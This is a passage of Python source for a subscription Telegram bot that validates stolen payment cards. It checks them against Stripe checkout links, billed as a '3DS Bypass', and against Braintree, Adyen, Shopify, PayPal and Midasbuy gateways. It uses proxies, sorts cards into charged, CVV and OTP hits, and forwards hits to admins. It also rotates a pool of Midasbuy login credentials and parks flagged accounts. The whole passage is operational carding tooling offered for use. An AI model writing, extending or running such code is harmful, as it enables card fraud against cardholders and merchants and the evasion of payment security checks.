            bank = gateway_card_info.get('bank_name', "Unknown Bank")
            scheme = gateway_card_info.get('scheme', "Unknown")
            card_type = gateway_card_info.get('type', "Unknown")
            country = gateway_card_info.get('country_full_name', "Unknown Country")
            emoji = gateway_card_info.get('country_flag', "🌍")
            level = gateway_card_info.get('level', "Unknown")
            bin_format = gateway_card_info.get('bin_format', f"{cc[:6]} - {scheme} - {card_type}")
            proxy_ip = result.get('proxy_ip', 'Direct')
            formatted_ip = format_ip_display(proxy_ip)

            self.stats['processed'] += 1

            gateway_status = result.get('status', 'declined')
            result_type = result.get('result_type', '')
            gateway_message = result.get('message', '')
            self.current_result = gateway_message or gateway_status

            result_type_for_admin = None
            is_important_result = False

            if result_type == 'URL_EXPIRED':
                try:
                    self.bot_instance.send_message(
                        self.user_id,
                        premium_emoji(
                            "⚠️ <b>الرابط انتهى صلاحيته!</b>\n\n"
                            "Stripe Checkout URLs بتموت بسرعة.\n"
                            "ابعت رابط جديد مع <code>/ss</code>"
                        ),
                        parse_mode='HTML'
                    )
                except Exception:
                    pass
                self.stop()
                return False

            if gateway_status == 'approved':
                self.approved_cards.append(cc)
                if result_type == "CHARGE":
                    msg_result = "#CHARGED"
                    status_emoji = "𝐂𝐇𝐀𝐑𝐆𝐄𝐃 💸🔥"
                    self.stats['charge'] += 1
                    result_type_for_admin = "CHARGE"
                    is_important_result = True
                elif result_type == "CVV":
                    msg_result = "#CVV"
                    status_emoji = "𝐂𝐕𝐕 ✅"
                    is_important_result = True
                elif result_type == "OTP":
                    msg_result = "#OTP"
                    status_emoji = "𝐎𝐓𝐏 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃 🔑"
                    self.stats['otp'] += 1
                    result_type_for_admin = "OTP"
                    self.otp_cards.append(cc)
                    # لو فحص جماعي (>10) → ما نبعتش فوري، هيتجمع في ملف
                    if self.stats['total'] > 10:
                        is_important_result = False
                    else:
                        is_important_result = True
                else:
                    msg_result = "#CVV"
                    status_emoji = "𝐂𝐕𝐕 ✅"
                    is_important_result = True
            elif gateway_status == 'error':
                err_txt = gateway_message[:80] if gateway_message else "unknown"
                msg_result = f"#ERROR - {err_txt}"
                status_emoji = "⚠️ ERROR"
                self.stats['error'] += 1
                is_important_result = True
            else:
                msg_result = "#Declined"
                status_emoji = "𝐃𝐄𝐂𝐋𝐈𝐍𝐄𝐃 ❌"
                self.stats['declined'] += 1
                if gateway_message and self.is_single_card:
                    decline_reason = gateway_message[:50]
                    msg_result = f"#Declined - {decline_reason}"

            send_to_user = self.is_single_card or is_important_result

            if send_to_user:
                user_username = getattr(self.message_context.from_user, 'username', None)
                user_display = f"@{user_username}" if user_username else f"User ID: {self.user_id}"
                sections = [
                    ("💳 CARD", cc),
                    ("✨ STATUS", status_emoji),
                    ("📝 RESULT", msg_result),
                    ("⚙️ GATEWAY", "Stripe 3DS Bypass 🔐"),
                    ("🌐 PROXY", f"{formatted_ip} [LIVE]"),
                    ("SEPARATOR", ""),
                    ("📊 BIN", bin_format),
                    ("🌍 COUNTRY", f"{country} - {emoji}"),
                    ("🏦 BANK", bank),
                    ("SEPARATOR", ""),
                    ("🤵 BY", user_display),
                ]
                msg_content = format_bot_message("💳 CARD CHECK RESULT", sections)
                try:
                    self.bot_instance.send_message(self.user_id, msg_content, parse_mode='HTML')
                except Exception as e:
                    logging.error(f"[3DS] send failed: {e}")

            if gateway_status == 'approved' and result_type_for_admin in ["CHARGE", "OTP"]:
                send_to_admin_charge(
                    cc, result_type_for_admin, bank, scheme, card_type,
                    country, emoji, "Stripe 3DS 🔐",
                    self.user_id,
                    getattr(self.message_context.from_user, 'username', None) or "N/A",
                    level,
                )

            if not self.is_single_card:
                self.update_processing_message(cc)

            time.sleep(random.randint(0, 1))

        except Exception as e:
            logging.error(f"[Stripe3DS] process_card error for {cc}: {e}")

        return not self.is_stopped()

    def run(self, cards_list):
        try:
            self.stats['total'] = len(cards_list)
            self.is_single_card = (self.stats['total'] == 1)
            self.is_first_card = True

            if self.stats['total'] == 0:
                self.stop()
                return

            max_cards = 100
            if self.stats['total'] > max_cards:
                cards_list = cards_list[:max_cards]
                self.stats['total'] = len(cards_list)
                self.is_single_card = (self.stats['total'] == 1)

            if not self.is_single_card:
                self.update_processing_message("Starting...")

            for cc in cards_list:
                if self.is_stopped():
                    break
                if not self.process_card(cc):
                    break

            # ── OTP file (only if > 10 cards) ──
            if self.otp_cards and self.stats['total'] > 10:
                try:
                    ts = int(time.time())
                    fname = f"otp_stripe_3ds_{self.user_id}_{ts}.txt"
                    with open(fname, 'w', encoding='utf-8') as f:
                        f.write("━" * 40 + "\n")
                        f.write("        🔐  OTP CARDS (Stripe 3DS)\n")
                        f.write("━" * 40 + "\n\n")
                        for i, c in enumerate(self.otp_cards, 1):
                            f.write(f"  {i:>3}. {c}\n")
                        f.write("\n" + "━" * 40 + "\n")
                        f.write(f"  ⚙️  Gateway : Stripe 3DS Bypass\n")
                        f.write(f"  📊  Total   : {len(self.otp_cards)}\n")
                        f.write(f"  ⏱️  Time    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                        f.write("━" * 40 + "\n")
                    with open(fname, 'rb') as f:
                        self.bot_instance.send_document(
                            self.user_id, f,
                            caption=premium_emoji(
                                f"🔐 <b>OTP Cards — Stripe 3DS</b>\n\n"
                                f"📊 <b>{len(self.otp_cards)}</b> card(s) saved"
                            ),
                            parse_mode='HTML'
                        )
                    try:
                        os.remove(fname)
                    except Exception:
                        pass
                except Exception as e:
                    logging.error(f"[Stripe3DS] OTP file send failed: {e}")

            send_approved_summary_file(
                self.bot_instance, self.user_id, "Stripe 3DS Bypass",
                self.approved_cards, force=False
            )
            if not self.is_stopped():
                try:
                    self.bot_instance.send_message(
                        self.user_id,
                        "Scanning complete! All cards have been processed."
                    )
                except Exception:
                    pass
        except Exception as e:
            logging.error(f"[Stripe3DS] run error: {e}")
        finally:
            unregister_checker(self.user_id, self)


stripe3ds_pending = {}
stripe3ds_pending_lock = threading.Lock()
STRIPE3DS_PENDING_TTL = 300

# ── Combo Tools state ──
combo_pending = {}
combo_pending_lock = threading.Lock()
COMBO_PENDING_TTL = 600


def _combo_cleanup():
    now = time.time()
    with combo_pending_lock:
        for uid in [u for u, d in combo_pending.items()
                    if now - d.get('ts', 0) > COMBO_PENDING_TTL]:
            del combo_pending[uid]


def _txt_fork_kb(fid):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("💳 Check Card", callback_data=f"txtfork_check_{fid}", style="success"),
        types.InlineKeyboardButton("🧰 Combo Tools", callback_data=f"txtfork_combo_{fid}", style="primary"),
    )
    return kb


def _combo_menu_kb(fid):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("📂 Split", callback_data=f"combo_split_{fid}", style="primary"),
        types.InlineKeyboardButton("🔀 Shuffle", callback_data=f"combo_shuffle_{fid}", style="primary"),
        types.InlineKeyboardButton("🔍 Extract", callback_data=f"combo_extract_{fid}", style="primary"),
        types.InlineKeyboardButton("✨ Dedup", callback_data=f"combo_dedup_{fid}", style="primary"),
        types.InlineKeyboardButton("➕ Merge", callback_data=f"combo_merge_{fid}", style="primary"),
        types.InlineKeyboardButton("📊 Count", callback_data=f"combo_count_{fid}", style="primary"),
        types.InlineKeyboardButton("🧹 Clean", callback_data=f"combo_clean_{fid}", style="danger"),
    )
    return kb


def _gateway_kb_from_fid(fid):
    markup = types.InlineKeyboardMarkup(row_width=2)
    b = [
        ("Stripe AUTH", f"gateway_choice_mejor_{fid}", "5472250091332993630"),
        ("Stripe Charge 1$", f"gateway_choice_charge_{fid}", "6172325362534451286"),
        ("Braintree Auth (AVS)", f"gateway_choice_charity_{fid}", "5890854405913188093"),
        ("MONTANA 1$", f"gateway_choice_montana_{fid}", "5357361983907700546"),
        ("Shopify", f"gateway_choice_shopify_{fid}", "6321225560789877992"),
        ("Adyen 13$", f"gateway_choice_adyen_{fid}", "5188481279963715781"),
        ("Braintree VBV", f"gateway_choice_vbv_{fid}", "5219672809936006424"),
        ("NMI $10 💸", f"gateway_choice_authnet_{fid}", "5472030678633684592"),
        ("Braintree $1 💸", f"gateway_choice_bt_{fid}", "5472030678633684592"),
        ("Stripe $2 💸", f"gateway_choice_st2_{fid}", "5472030678633684592"),
        ("Braintree PayPal", f"gateway_choice_bt_612_{fid}", "5472030678633684592"),
        ("Midasbuy 🎮", f"gateway_choice_midas_{fid}", "6321225560789877992"),
        ("PayPal $7 💸", f"gateway_choice_pp_{fid}", "5357361983907700546"),
    ]
    markup.add(*[types.InlineKeyboardButton(t, callback_data=d, style="success",
                                            icon_custom_emoji_id=i) for t, d, i in b])
    return markup


def _stripe3ds_cleanup_pending():
    now = time.time()
    with stripe3ds_pending_lock:
        expired = [uid for uid, d in stripe3ds_pending.items()
                   if now - d.get('ts', 0) > STRIPE3DS_PENDING_TTL]
        for uid in expired:
            del stripe3ds_pending[uid]


def _stripe3ds_extract_url(text):
    m = re.search(r'https?://[^\s]+', text or "")
    if not m:
        return None
    url = m.group(0).strip()
    if 'cs_live_' in url or 'cs_test_' in url:
        return url
    return None


def _stripe3ds_start_check(message, user_id, checkout_url, cards):
    try:
        checker = Stripe3DSChecker(bot, user_id, message, checkout_url)
        register_checker(user_id, checker)
        bot.reply_to(
            message,
            premium_emoji(
                f"🚀 <b>Starting Stripe 3DS Bypass</b>\n\n"
                f"📁 Cards: <b>{len(cards)}</b>\n"
                f"🔗 URL: <code>{checkout_url[:60]}...</code>"
            ),
            parse_mode='HTML'
        )
        t = threading.Thread(target=checker.run, args=(cards,), daemon=True)
        t.start()
    except Exception as e:
        logging.error(f"[Stripe3DS] start_check failed: {e}")
        try:
            bot.reply_to(message, premium_emoji(f"❌ حدث خطأ: {str(e)[:80]}"))
        except Exception:
            pass


@bot.message_handler(func=lambda m: m.text and (m.text.startswith('/ss') or m.text.startswith('.ss')))
def stripe_3ds_handler(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return

    expiry_time = get_subscription(user_id)
    if not expiry_time:
        bot.reply_to(message, premium_emoji("❌ You need a valid subscription. Contact: @WTF_Ughh"))
        return

    if is_user_busy(user_id):
        bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
        return

    _stripe3ds_cleanup_pending()

    text = message.text.strip()
    prefix = '/ss' if text.lower().startswith('/ss') else '.ss'
    body = text[len(prefix):].strip()

    checkout_url = _stripe3ds_extract_url(body)

    if not checkout_url:
        bot.reply_to(
            message,
            premium_emoji(
                "🔐 <b>ابعت Stripe Checkout URL مع الأمر</b>\n\n"
                "<b>الاستخدام:</b>\n"
                "<code>/ss https://checkout.example.com/c/pay/cs_live_...#...</code>\n\n"
                "أو:\n"
                "<code>/ss https://... card|mm|yy|cvv</code>"
            ),
            parse_mode='HTML'
        )
        return

    remaining = body.replace(checkout_url, '', 1).strip()
    cards_to_check = parse_card_formats(remaining) if remaining else []

    if not cards_to_check:
        with stripe3ds_pending_lock:
            stripe3ds_pending[user_id] = {
                'url': checkout_url,
                'chat_id': message.chat.id,
                'ts': time.time(),
            }
        bot.reply_to(
            message,
            premium_emoji(
                "✅ <b>تم استلام الرابط</b>\n\n"
                "📎 <b>ابعت الكارت الآن</b>\n"
                "<i>(أو ارد على رسالة/ملف فيه الكارت)</i>\n\n"
                f"🔗 <code>{checkout_url[:60]}...</code>\n"
                "⏳ صالح لمدة 5 دقائق"
            ),
            reply_markup=types.ForceReply(selective=True),
            parse_mode='HTML'
        )
        return

    _stripe3ds_start_check(message, user_id, checkout_url, cards_to_check)


@bot.message_handler(func=lambda m: (
    m.from_user.id in stripe3ds_pending and
    m.from_user.id not in settings_state and
    m.text and not m.text.startswith('/') and not m.text.startswith('.')
))
def stripe_3ds_card_received(message):
    user_id = message.from_user.id

    with stripe3ds_pending_lock:
        pending = stripe3ds_pending.get(user_id)

    if not pending:
        return

    if time.time() - pending.get('ts', 0) > STRIPE3DS_PENDING_TTL:
        with stripe3ds_pending_lock:
            stripe3ds_pending.pop(user_id, None)
        bot.reply_to(
            message,
            premium_emoji("⏳ <b>الطلب انتهت صلاحيته.</b>\nابعت <code>/ss URL</code> من جديد."),
            parse_mode='HTML'
        )
        return

    cards_to_check = parse_card_formats(message.text)
    if not cards_to_check:
        bot.reply_to(
            message,
            premium_emoji("❌ <b>مفيش كارت صالح في الرسالة.</b>\nابعت الكارت كده:\n<code>4242...|12|30|123</code>"),
            parse_mode='HTML'
        )
        return

    with stripe3ds_pending_lock:
        stripe3ds_pending.pop(user_id, None)

    _stripe3ds_start_check(message, user_id, pending['url'], cards_to_check)

@bot.message_handler(func=lambda m: m.text and re.match(r'^[/.]ad(?=\s|$|@)', m.text))
def adyen_checker_handler(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    if not check_membership(user_id, message.chat.id): return
    expiry_time = get_subscription(user_id)
    if not expiry_time:
        bot.reply_to(message, premium_emoji("❌ You need a valid subscription. Contact: @WTF_Ughh"))
        return
    if is_user_busy(user_id):
        bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل. يرجى الانتظار."))
        return
    input_text = ""
    if message.reply_to_message:
        if message.reply_to_message.text:
            input_text = message.reply_to_message.text
        elif message.reply_to_message.document:
            return handle_document(message.reply_to_message)
        else:
            bot.reply_to(message, premium_emoji("❌ Replied message does not contain text or a document."))
            return
    else:
        parts = message.text.split(maxsplit=1)
        if len(parts) > 1: input_text = parts[1]
    cards = parse_card_formats(input_text)
    if not cards:
        bot.reply_to(message, premium_emoji("❌ Please provide valid cards."))
        return
    cards = cards[:100]
    checker = AdyenChecker(bot, user_id, message)
    register_checker(user_id, checker)
    bot.reply_to(message, premium_emoji(f"🚀 Starting Adyen check for {len(cards)} cards..."))
    threading.Thread(target=checker.run, args=(cards,), daemon=True).start()


# ==================== Midasbuy PUBG ====================
MIDAS_COUNTRIES = [
    ("eg", "🇪🇬 Egypt",  "EGP"),
    ("il", "🇮🇱 Israel", "ILS"),
    ("us", "🇺🇸 USA",    "USD"),
    ("gb", "🇬🇧 UK",     "GBP"),
    ("tr", "🇹🇷 Turkey", "TRY"),
    ("sa", "🇸🇦 Saudi",  "SAR"),
    ("ae", "🇦🇪 UAE",    "AED"),
]
_MIDAS_COUNTRY_MAP = {c[0]: c for c in MIDAS_COUNTRIES}


def _build_mdset_panel(user_id):
    """Build the /mdset panel message + buttons."""
    from gates.midas.pubg import load_players_txt

    player = get_user_midas_player(user_id)
    mode = get_user_midas_mode(user_id)
    players_txt = load_players_txt()
    mode_line = ("🔁 Rotate from player.txt" if mode == "txt"
                 else "🆔 Single ID")

    if player:
        c = _MIDAS_COUNTRY_MAP.get(player.get("region", "eg"), MIDAS_COUNTRIES[0])
        pname = player.get("username") or ""
        name_line = (f"🎮 Single: <code>{pname}</code>\n" if pname
                     else "🎮 Single: <i>not set ❌</i>\n")
        body = (
            f"🎮 <b>Midasbuy Player</b>\n\n"
            f"📌 Mode: <b>{mode_line}</b>\n"
            f"{name_line}"
            f"🆔 openid: <code>{player['openid']}</code>\n"
            f"🎯 zoneid: <code>{player['zoneid']}</code>\n"
            f"🌍 region: {c[1]} <code>{c[0].upper()}</code>\n"
            f"💵 currency: <code>{c[2]}</code>\n"
            f"📄 player.txt: <b>{len(players_txt)}</b> ID(s)\n"
        )
    else:
        body = (
            f"🎮 <b>Midasbuy Player</b>\n\n"
            f"📌 Mode: <b>{mode_line}</b>\n"
            f"📄 player.txt: <b>{len(players_txt)}</b> ID(s)\n\n"
            f"<i>Not configured — tap “Set openid” or pick from player.txt.</i>\n"
        )

    markup = types.InlineKeyboardMarkup(row_width=2)
    toggle_label = ("🆔 Switch to Single ID" if mode == "txt"
                    else "🔁 Switch to player.txt")
    markup.add(
        types.InlineKeyboardButton(toggle_label, callback_data="mdset_toggle_mode",
                                   style="primary"),
        types.InlineKeyboardButton("🆔 Set openid", callback_data="mdset_set_openid",
                                   style="primary"),
    )
    markup.add(types.InlineKeyboardButton("🔄 Refresh", callback_data="mdset_refresh",
                                          style="primary"))

    row = []
    for code, label, cur in MIDAS_COUNTRIES:
        row.append(types.InlineKeyboardButton(
            label, callback_data=f"mdset_country_{code}", style="success"))
        if len(row) == 2:
            markup.row(*row); row = []
    if row:
        markup.row(*row)

    if players_txt:
        idx_row = []
        for i, p in enumerate(players_txt[:9]):
            idx_row.append(types.InlineKeyboardButton(
                f"👤 {p['openid']}·{p['zoneid']}",
                callback_data=f"mdset_pick_{i}", style="success"))
            if len(idx_row) == 3:
                markup.row(*idx_row); idx_row = []
        if idx_row:
            markup.row(*idx_row)

    markup.add(types.InlineKeyboardButton("🔙 رجوع",
                                          callback_data="set_back_to_settings",
                                          style="danger"))
    return body, markup

@bot.message_handler(func=lambda m: m.text and re.match(r'^[/.]mdset(?=\s|$)', m.text))
def midas_set_player(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
    args = message.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip():
        # لوحة الأزرار — الافتراضية
        body, markup = _build_mdset_panel(user_id)
        panel_msg = bot.reply_to(message, premium_emoji(body),
                                 reply_markup=markup, parse_mode='HTML')
        _auto_delete_msg(message.chat.id, panel_msg.message_id, 30)
        return
    body = args[1].strip().replace('/', '|')
    parts = [p.strip() for p in body.split('|') if p.strip()]
    if not parts:
        bot.reply_to(message, premium_emoji("❌ Invalid format")); return
    openid = parts[0]
    zoneid = parts[1] if len(parts) > 1 else "1"
    region = (parts[2] if len(parts) > 2 else "eg").lower()
    currency = parts[3] if len(parts) > 3 else ""
    if not openid.isdigit() or not zoneid.isdigit():
        bot.reply_to(message, premium_emoji("❌ openid and zoneid must be numeric")); return
    if not re.match(r'^[a-z]{2,3}$', region):
        bot.reply_to(message, premium_emoji("❌ region must be 2-3 letter code (eg, us, th, sg...)")); return

    # persist player without username (clears any old name)
    set_user_midas_player(user_id, openid, zoneid, region, currency,
                          username="")

    cur_disp = currency or "(auto)"
    status_msg = bot.reply_to(message, premium_emoji(
        f"⏳ <b>Detecting player name...</b>\n\n"
        f"🆔 openid: <code>{openid}</code>\n"
        f"🎯 zoneid: <code>{zoneid}</code>\n"
        f"🌍 region: <code>{region.upper()}</code>\n"
        f"💵 currency: <code>{cur_disp}</code>"), parse_mode='HTML')

    def _detect():
        name = ""
        try:
            proxies = get_gateway_proxies(user_id, 'midasbuy')
            proxy = random.choice(proxies) if proxies else None
            name = midas_lookup_player(openid, zoneid, region, proxy_str=proxy)
        except Exception as e:
            logging.warning(f"[mdset] lookup failed: {e}")

        if name:
            try:
                set_user_midas_player(user_id, openid, zoneid, region,
                                      currency, username=name)
            except Exception as e:
                logging.error(f"[mdset] save username failed: {e}")

        player_disp = name or openid
        if name:
            suffix = "✅ <i>name detected and saved</i>"
        else:
            suffix = "⚠️ <i>couldn't detect name — will retry on first /md</i>"

        try:
            bot.edit_message_text(
                chat_id=status_msg.chat.id,
                message_id=status_msg.message_id,
                text=premium_emoji(
                    f"✅ <b>Midasbuy player saved</b>\n\n"
                    f"🎮 Player: <code>{player_disp}</code>\n"
                    f"🆔 openid: <code>{openid}</code>\n"
                    f"🎯 zoneid: <code>{zoneid}</code>\n"
                    f"🌍 region: <code>{region.upper()}</code>\n"
                    f"💵 currency: <code>{cur_disp}</code>\n\n"
                    f"{suffix}\n\n"
                    f"Now send: <code>/md CARD</code>"),
                parse_mode='HTML')
        except Exception:
            pass

    threading.Thread(target=_detect, daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data == "mdset_refresh")
def mdset_refresh_cb(call):
    user_id = call.from_user.id
    if call.from_user.id != user_id: return
    body, markup = _build_mdset_panel(user_id)
    try:
        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text=premium_emoji(body), reply_markup=markup, parse_mode='HTML')
    except Exception:
        pass
    bot.answer_callback_query(call.id, "🔄 refreshed")


@bot.callback_query_handler(func=lambda call: call.data == "mdset_toggle_mode")
def mdset_toggle_mode_cb(call):
    user_id = call.from_user.id
    cur = get_user_midas_mode(user_id)
    new = "txt" if cur == "single" else "single"
    set_user_midas_mode(user_id, new)
    body, markup = _build_mdset_panel(user_id)
    try:
        bot.edit_message_text(chat_id=call.message.chat.id,
                              message_id=call.message.message_id,
                              text=premium_emoji(body), reply_markup=markup,
                              parse_mode='HTML')
    except Exception:
        pass
    label = "player.txt (rotate)" if new == "txt" else "Single ID"
    bot.answer_callback_query(call.id, f"✅ Mode: {label}")


@bot.callback_query_handler(func=lambda call: call.data.startswith("mdset_pick_"))
def mdset_pick_cb(call):
    from gates.midas.pubg import load_players_txt
    user_id = call.from_user.id
    try:
        idx = int(call.data.split("mdset_pick_", 1)[1])
        players = load_players_txt()
        p = players[idx]
    except Exception:
        bot.answer_callback_query(call.id, "❌ انتهت صلاحية القائمة — Refresh")
        return

    cur = get_user_midas_player(user_id) or {}
    region = cur.get("region", "eg")
    currency = cur.get("currency") or _MIDAS_COUNTRY_MAP.get(region, ("", "", "USD"))[2]

    set_user_midas_mode(user_id, "single")
    set_user_midas_player(user_id, p["openid"], p["zoneid"], region,
                          currency, username="")

    bot.answer_callback_query(call.id, f"✅ Picked {p['openid']}")

    def _lookup():
        name = ""
        try:
            proxies = get_gateway_proxies(user_id, 'midasbuy')
            proxy = random.choice(proxies) if proxies else None
            name = midas_lookup_player(p["openid"], p["zoneid"], region,
                                        proxy_str=proxy)
        except Exception as e:
            logging.warning(f"[mdset] pick lookup failed: {e}")
        if name:
            try:
                set_user_midas_player(user_id, p["openid"], p["zoneid"],
                                      region, currency, username=name)
            except Exception:
                pass
        body, markup = _build_mdset_panel(user_id)
        try:
            bot.edit_message_text(chat_id=call.message.chat.id,
                                  message_id=call.message.message_id,
                                  text=premium_emoji(body), reply_markup=markup,
                                  parse_mode='HTML')
        except Exception:
            pass

    threading.Thread(target=_lookup, daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data == "mdset_set_openid")
def mdset_set_openid_cb(call):
    user_id = call.from_user.id
    set_user_midas_account  # noqa (just import guard)
    settings_state[user_id] = {"mode": "mdset_openid"}
    prompt = bot.send_message(
        call.message.chat.id,
        premium_emoji(
            "🆔 <b>Send openid only</b>\n\n"
            "Example: <code>52318366297</code>"
        ),
        reply_markup=types.ForceReply(selective=True),
        parse_mode='HTML')
    settings_state[user_id]["bot_prompt_msg_id"] = prompt.message_id
    settings_state[user_id]["bot_prompt_chat_id"] = call.message.chat.id
    bot.answer_callback_query(call.id)


@bot.callback_query_handler(func=lambda call: call.data.startswith("mdset_country_"))
def mdset_country_cb(call):
    user_id = call.from_user.id
    code = call.data.split("mdset_country_", 1)[1]
    c = _MIDAS_COUNTRY_MAP.get(code)
    if not c:
        bot.answer_callback_query(call.id, "❌ unknown country")
        return
    player = get_user_midas_player(user_id)
    if not player:
        bot.answer_callback_query(call.id, "❌ set openid first", show_alert=True)
        return
    set_user_midas_player(
        user_id, player["openid"], player["zoneid"],
        region=code, currency=c[2],
        username=player.get("username") or "")
    bot.answer_callback_query(call.id, f"✅ {c[1]} — {c[2]}")
    body, markup = _build_mdset_panel(user_id)
    try:
        bot.edit_message_text(
            chat_id=call.message.chat.id, message_id=call.message.message_id,
            text=premium_emoji(body), reply_markup=markup, parse_mode='HTML')
    except Exception:
        pass

@bot.message_handler(func=lambda m: m.text and re.match(r'^[/.]mdacc(?=\s|$)', m.text))
def midas_account_handler(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return

    parts = message.text.split(maxsplit=1)
    arg = parts[1].strip() if len(parts) > 1 else ""
    pinned = get_user_midas_account(user_id)

    if not arg:
        try:
            import gates.midas.pubg as _mg
            _mg.is_midas_account_available()
            pool_n = len(_mg._accounts)
            awake_n = _mg.get_awake_accounts_count()
            sleeping = _mg.get_sleeping_accounts()
        except Exception:
            pool_n, awake_n, sleeping = 0, 0, []
        claimed = get_user_claimed_midas(user_id)
        mode = (f"🔒 Pinned: <code>{pinned.split(':', 1)[0]}</code>"
                if pinned else "🔄 Auto-rotate (from midas.txt)")

        sleep_lines = ""
        if sleeping:
            sleep_lines = "\n<b>😴 Sleeping (SYSTEM_REVIEW):</b>\n"
            for email, until, reason in sleeping[:5]:
                rem = until - int(time.time())
                rem_h, rem_m = max(0, rem // 3600), max(0, (rem % 3600) // 60)
                sleep_lines += f"• <code>{email}</code> — {rem_h}h {rem_m}m\n"
            if len(sleeping) > 5:
                sleep_lines += f"<i>... and {len(sleeping)-5} more</i>\n"

        bot.reply_to(message, premium_emoji(
            f"🎮 <b>Midasbuy Account Settings</b>\n\n"
            f"<b>Current mode:</b> {mode}\n"
            f"<b>Pool:</b> {awake_n} awake / {pool_n} total\n"
            f"<b>Your claimed:</b> {len(claimed)}\n"
            f"{sleep_lines}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"<code>/mdacc email:pass</code> — pin an account\n"
            f"<code>/mdacc auto</code> — back to rotation\n"
            f"<code>/mdacc list</code> — your claimed accounts\n"
            f"<code>/mdacc sleep</code> — view sleeping accounts\n"
            f"<code>/mdacc wake email</code> — force wake an account\n"
            f"<code>/mdacc resetusage</code> — reset 5-check counters\n\n"
            f"<i>SYSTEM_REVIEW accounts sleep 24h. On CHARGE, account auto-claimed.</i>"
        ), parse_mode='HTML')
        return

    low = arg.lower()

    if low in ("auto", "reset", "clear"):
        set_user_midas_account(user_id, None)
        bot.reply_to(message, premium_emoji(
            "✅ <b>Mode: AUTO</b>\n\n"
            "Will rotate from <code>midas.txt</code> on each check."
        ), parse_mode='HTML')
        return

    if low in ("resetusage", "reset_usage", "resetchecks"):
        try:
            import gates.midas.pubg as _mg
            _mg.reset_account_usage()
            bot.reply_to(message, premium_emoji(
                "✅ <b>Usage counters reset</b>\n\n"
                "كل الحسابات رجعت متاحة (5 فحوصات من جديد)."
            ), parse_mode='HTML')
        except Exception as e:
            bot.reply_to(message, premium_emoji(f"❌ {e}"))
        return

    if low in ("sleep", "sleeping"):
        try:
            import gates.midas.pubg as _mg
            sleeping = _mg.get_sleeping_accounts()
        except Exception:
            sleeping = []
        if not sleeping:
            bot.reply_to(message, premium_emoji("😴 <b>No sleeping accounts.</b>"),
                         parse_mode='HTML')
            return
        lines = []
        now_ts = int(time.time())
        for email, until, reason in sleeping[:30]:
            rem = until - now_ts
            h, m = rem // 3600, (rem % 3600) // 60
            lines.append(f"• <code>{email}</code> — {h}h {m}m ({reason})")
        tail = (f"\n<i>... and {len(sleeping)-30} more</i>"
                if len(sleeping) > 30 else "")
        bot.reply_to(message, premium_emoji(
            "😴 <b>Sleeping midas accounts</b>\n\n"
            + "\n".join(lines) + tail
            + "\n\n<i>Use <code>/mdacc wake email</code> to force wake.</i>"
        ), parse_mode='HTML')
        return

    if low.startswith("wake "):
        email = arg.split(maxsplit=1)[1].strip().lower()
        try:
            import gates.midas.pubg as _mg
            d = _mg._load_sleep()
            if email in d:
                del d[email]
                _mg._save_sleep(d)
                bot.reply_to(message, premium_emoji(
                    f"✅ <b>Woke:</b> <code>{email}</code>"
                ), parse_mode='HTML')
            else:
                bot.reply_to(message, premium_emoji(
                    f"ℹ️ <code>{email}</code> not in sleep list."
                ), parse_mode='HTML')
        except Exception as e:
            bot.reply_to(message, premium_emoji(f"❌ {e}"))
        return

    if low in ("list", "show", "claimed"):
        rows = get_user_claimed_midas(user_id)
        if not rows:
            bot.reply_to(message, premium_emoji(
                "🎮 <b>You have no claimed accounts yet.</b>\n\n"
                "Get a <b>CHARGE</b> with <code>/md</code> to claim one."
            ), parse_mode='HTML')
            return
        lines = []
        for acc, rt, ts in rows[:20]:
            email = acc.split(":", 1)[0]
            lines.append(f"• <code>{email}</code> — {rt} <i>({ts})</i>")
        tail = f"\n\n<i>... and {len(rows) - 20} more</i>" if len(rows) > 20 else ""
        bot.reply_to(message, premium_emoji(
            "🎮 <b>Your claimed midasbuy accounts</b>\n\n"
            + "\n".join(lines) + tail
        ), parse_mode='HTML')
        return

    if not re.match(r'^[\w.+\-]+@[\w.\-]+\.\w+:\S+$', arg):
        bot.reply_to(message, premium_emoji(
            "❌ <b>Invalid format.</b>\n\n"
            "<b>Usage:</b>\n"
            "<code>/mdacc</code> — show status\n"
            "<code>/mdacc email:pass</code> — pin account\n"
            "<code>/mdacc auto</code> — back to rotation\n"
            "<code>/mdacc list</code> — claimed accounts"
        ), parse_mode='HTML')
        return

    set_user_midas_account(user_id, arg)
    email = arg.split(":", 1)[0]
    bot.reply_to(message, premium_emoji(
        f"✅ <b>Pinned midasbuy account</b>\n\n"
        f"🔑 <code>{email}</code>\n\n"
        f"Will be used for your <code>/md</code> checks until changed.\n"
        f"<i>Send <code>/mdacc auto</code> to revert to rotation.</i>"
    ), parse_mode='HTML')


@bot.message_handler(func=lambda m: m.text and re.match(r'^[/.]md(?=\s|$)', m.text))
def midas_check_handler(message):
    user_id = message.from_user.id
    if not require_proxies_or_warn(message.chat.id, user_id):
        return
    with user_locks_lock:
        if user_id not in user_locks:
            user_locks[user_id] = threading.Lock()
        user_lock = user_locks[user_id]
    if not user_lock_acquire(user_id, user_lock):
        bot.reply_to(message, premium_emoji("⚠️ لديك عملية قيد المعالجة بالفعل.")); return
    try:
        if not check_membership(user_id, message.chat.id):
            return
        if not get_subscription(user_id):
            bot.reply_to(message, premium_emoji("❌ You need a valid subscription.")); return
        if is_user_busy(user_id):
            bot.reply_to(message, premium_emoji("❌ لديك عملية فحص نشطة بالفعل.")); return

        mode = get_user_midas_mode(user_id)
        player = get_user_midas_player(user_id)

        if mode == "txt":
            from gates.midas.pubg import load_players_txt
            if not load_players_txt():
                bot.reply_to(message, premium_emoji(
